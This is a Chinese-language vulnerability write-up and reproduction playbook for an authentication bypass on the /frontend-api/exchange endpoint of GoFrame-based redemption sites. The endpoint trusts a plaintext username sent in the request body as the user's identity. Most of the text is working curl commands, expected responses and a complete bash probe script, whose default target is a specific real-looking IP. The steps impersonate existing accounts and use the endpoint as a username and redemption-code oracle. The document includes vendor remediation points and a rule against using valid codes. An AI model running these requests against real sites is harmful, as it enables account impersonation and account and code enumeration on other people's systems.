# /frontend-api/exchange：身份载体是 body.userToken，而它的取值就是明文用户名

## 0. 适用面与前置

- 目标形态：自研会员/代充/兑换站，响应头 `Server: GoFrame HTTP Server`，前端 SPA 位于 `/user-new/`，API 前缀 `/frontend-api/*`，会话头族 `share-session` / `share-device`（本端点不需要）。
- 服务端自报开关（免鉴权）：`GET /frontend-api/getLoginConfig` → `{"code":1,"data":{"backendVersion":"...","isEnableExchange":true,"isEnableRegister":true,"isEnableLoginTurnstile":false,...}}`
  - `isEnableExchange=true` 是**前置条件**；为 false 时该业务路由不成立，不要硬打。
- 前置条件：**零账号 / 零 Cookie / 零 Authorization / 零 device-id**；只需知道**一个已存在的用户名**（注册页自选，`/frontend-api/getme` 的 `data.userToken` 也回显同名值）。
- 复现只需一个**自造的无效兑换码**，无需有效码。
- 纪律：只用自己的假码。不要猜他人兑换码、不要兑换任何有效码（真实兑换会物化权益，越界）。
- 通道：必须 `curl --noproxy '*'` 直连源站。走平台 mitm / 本机 HTTP 代理会被改写响应或直接得到 401 假阴性（本类目标第一大假阴性来源）。
- 节奏：串行，间隔 ≥3s。本端点实测零 429 / 零 Retry-After / 无限速响应头。

## 1. 五发定型（缺一不可）

### 1.0 功能开关自证（前提）

```bash
curl -sS --noproxy '*' -D - 'http://<IP>:38300/frontend-api/getLoginConfig'
```

```json
{"code":1,"data":{"backendVersion":"2026...","isEnableExchange":true,"isEnableRegister":true,
 "isEnableLoginTurnstile":false,"isEnableMailRegister":true,"siteName":"..."}}
```

判据：`isEnableExchange=true` + `isEnableLoginTurnstile=false`。这两条先落盘，否则对方可辩称"功能没开/被验证码拦了"。

### 1.1 基线：匿名空体在鉴权层被拒

```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{}' 'http://<IP>:38300/frontend-api/exchange' | tee b0.json | wc -c
```

```json
{"code":-1,"msg":"用户验证失败，请重新登陆"}      # 56B
```

注意：**HTTP 状态码是 200，鉴权失败在业务信封里**（`code:-1`）。判鉴权别只看 HTTP code。

### 1.2 负控：只给码不给身份，仍被拒

```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"redemptionCode":"zz36a1ef12"}' 'http://<IP>:38300/frontend-api/exchange'
# → 同样 56B / md5 与 1.1 完全一致：{"code":-1,"msg":"用户验证失败，请重新登陆"}
```

带失效 Cookie 重复同发，仍同 56B 同 md5。两组负控合起来排除「带码即放行」「有 Cookie 就放行」，说明鉴权确实看**身份载体**字段。

### 1.3 主判据：零 Cookie，仅凭 body.userToken 进入兑换校验层

```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"userToken":"<已存在用户名>","redemptionCode":"zz36a1ef12"}' \
  'http://<IP>:38300/frontend-api/exchange'
```

```json
{"code":0,"msg":"瞎猜兑换码是不对的哦～"}      # 52B
```

判据：拿到的不是 1.1 的 56B 鉴权信封，而是**兑换码校验分支的业务文案** ⇒ 已越过鉴权进入 handler。
换第二个无效码（如 `zz8e6b5035`）复测，应稳定复现 52B / 同一 md5，排除偶发。

### 1.4 证伪校准：用户名不存在回 40B

```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"userToken":"zzbogus_no_such_user_9988","redemptionCode":"zz8e6b5035"}' \
  'http://<IP>:38300/frontend-api/exchange'
```

```json
{"code":0,"msg":"用户名不存在！"}      # 40B
```

判据：40B ≠ 52B ≠ 56B，三者字节与 md5 全不同 ⇒
1. 服务端**真的按 body 里的用户名查库**，不是无条件放行、也不是回显；
2. 「身份 = 公开用户名」被坐实 —— 任何知道用户名的人都能以该身份走兑换；
3. 40B/52B 的差分天然构成**免鉴权用户名存在性 oracle**，52B/其他差分构成**兑换码有效性 oracle**。

### 1.5 路由级对照：兄弟端点不吃 body 身份

```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"userToken":"<已存在用户名>","page":1,"size":1}' \
  'http://<IP>:38300/frontend-api/getRedemptionList'
# → 200 / 56B / md5=23413454c693a021cf4a69ff69ce442c
#   {"code":-1,"msg":"用户验证失败，请重新登陆"}
```

判据：同前缀兄弟端点对同样的 `body.userToken` 一律 401 信封 ⇒ 全站鉴权整体在位，**缺口是 `/exchange` 这一条单路由**（写错/漏挂身份守卫），不是"全站无鉴权"。这一发是排除替代解释的关键，别省。

## 2. 判读速查表

| 输入 | 期望 | 结论 |
|---|---|---|
| GET /frontend-api/getLoginConfig 匿名 | 200 `isEnableExchange=true` | 功能开启（前提成立） |
| POST /exchange `{}` | 200 / 56B `code:-1` 用户验证失败 | 鉴权在位（基线） |
| POST /exchange 仅 `redemptionCode` | 200 / 56B 同 md5 | 排「带码即放行」 |
| POST /exchange 带失效 Cookie | 200 / 56B 同 md5 | 排「有 Cookie 即放行」 |
| POST /exchange `{userToken:<已存在>,redemptionCode:<假码>}` | 200 / **52B** `code:0` 瞎猜兑换码是不对的哦～ | **命中**：进入兑换校验层 |
| 同上换不存在用户名 | 200 / **40B** `code:0` 用户名不存在！ | 服务端按 body 用户名查库 ⇒ 身份=公开用户名 |
| POST /getRedemptionList 同 body.userToken | 200 / 56B 401 信封 | 单路由漏挂，非全站放行 |

## 3. 常见假阴性 / 假阳性

- **假阴性**：走了本机或平台代理 → 响应被改写 / TLS 被掐断 / 直接 401。必须 `--noproxy '*'`。
- **假阴性**：用户名拼错或已被删 → 落到 40B「用户名不存在」，被误判为"鉴权已修"。先用 `/frontend-api/getme`（自有会话）或注册流程确认用户名真实存在。
- **假阴性**：`isEnableExchange=false` → 路由未启用，任何请求都不成立，改天再试。
- **假阳性**：只发 1.3 一发就下结论。若站点全站无鉴权，任何端点都出业务 JSON —— 必须配 1.1（空体 56B）+ 1.5（兄弟端点 56B）把"单路由漏挂"与"全站放行"分开。
- **假阳性**：把 52B 当成"兑换成功"。52B 的文案是"瞎猜兑换码是不对的"，属**校验失败**分支；只有真的兑换成功才会有权益变化。本条主张的是**鉴权绕过 + oracle**，不是"已兑换成功"。
- **路由不存在**：GoFrame 上存在前缀级 catch-all（如 `/api/v1` 会 302 到 `/user-new/`），根级随机路径 404/9B 不足以判定某前缀已注册；以"同前缀多条 401 信封 + 本端点业务 JSON"作为强证据。

## 4. 影响边界与定级（medium）

- **已坐实**：
  1. 零凭据（零 Cookie / 零口令 / 零会话）可冒充任意已存在账号进入兑换业务层；
  2. 免鉴权**用户名存在性 oracle**（40B vs 52B/56B）；
  3. 免鉴权**兑换码有效性 oracle**（52B vs 其他分支），可无限速逐条试探（实测零 429）；
  4. 身份完全由客户端提交的公开标识决定，服务端未与任何会话/设备绑定。
- **未坐实**：本轮未持有任何有效兑换码，因此**未完成任何真实兑换**，也未取得任何权益。写报告必须保留这一句。
- **为什么是 medium 而不是 high**：兑换成功的最后一步仍需一枚真实有效码（或猜到），本轮只证明"门被绕开 + 可无限试码"；但对资金/权益下发链路而言，这一层是上分/兑换入口的**鉴权前提已被移除**。
- **与同站其它条目的关系**：同为 `/frontend-api` 前缀的逐 handler 挂载缺陷族（同站 checkPayStatus 等亦为个股漏挂），可做系统性遗漏面盘点。

## 5. 修复要点（给对方）

1. `/exchange` 纳入与 `/getRedemptionList`、`/getme` 相同的路由组，统一挂会话鉴权中间件；
2. **身份一律从服务端会话派生（uid）**，禁止从请求体读取 `userToken` 当身份；
3. 兑换码校验接口加频率限制 + 失败计数，避免成为无限速 oracle；
4. 用户名存在性判定不要在未鉴权分支上做差异化文案（统一为中性错误）。

## 6. 复现脚本

```bash
#!/usr/bin/env bash
# 用法: bash exchange_usertoken_probe.sh http://<IP>:38300 <已存在用户名> [无效兑换码]
set -u
B="${1:?base url, e.g. http://152.53.231.189:38300}"
U="${2:?一个已存在的用户名}"
CODE="${3:-zz$(date +%s)}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
J='Content-Type: application/json'

post() { # $1=path $2=json
  curl -sS -m 20 --noproxy '*' -A "$UA" -X POST -H "$J" -d "$2" \
    -D ./ex.hdr -o ./ex.bin -w '[%{http_code} %{size_download}B md5=' "$B$1"
  md5sum ./ex.bin | cut -d' ' -f1 | tr -d '\n'; echo ']'
  cat ./ex.bin; echo
}

echo '=== 0) 功能开关（期望 isEnableExchange=true）'
curl -sS -m 20 --noproxy '*' -A "$UA" "$B/frontend-api/getLoginConfig"; echo
sleep 3

echo '=== 1) 基线：空体（期望 56B code:-1 用户验证失败）'
post /frontend-api/exchange '{}'
sleep 3

echo '=== 2) 负控：只给码（期望 56B 同 md5）'
post /frontend-api/exchange "{\"redemptionCode\":\"$CODE\"}"
sleep 3

echo '=== 3) 主判据：body.userToken（期望 52B code:0 瞎猜兑换码是不对的哦～）'
post /frontend-api/exchange "{\"userToken\":\"$U\",\"redemptionCode\":\"$CODE\"}"
sleep 3

echo '=== 4) 证伪校准：不存在用户名（期望 40B 用户名不存在！）'
post /frontend-api/exchange "{\"userToken\":\"zzbogus_no_such_user_$RANDOM\",\"redemptionCode\":\"$CODE\"}"
sleep 3

echo '=== 5) 路由对照：getRedemptionList（期望 56B 401 信封）'
post /frontend-api/getRedemptionList "{\"userToken\":\"$U\",\"page\":1,\"size\":1}"
```

## 7. 证伪条件

出现以下任一即本条不成立：
- 1.1/1.2 基线不再是 56B `code:-1`，而是业务 JSON（说明该路由已补鉴权或功能已关）；
- 1.3 只带 body.userToken 仍回 56B `{"code":-1,"msg":"用户验证失败，请重新登陆"}`（说明服务端改了身份载体）；
- 1.4 不存在用户名与存在用户名响应逐字节相同（说明不再查库，oracle 部分失效，鉴权绕过主张也要重新评估）；
- 1.5 兄弟端点也吃 body.userToken 出业务数据（改按"全站无鉴权"另立条）。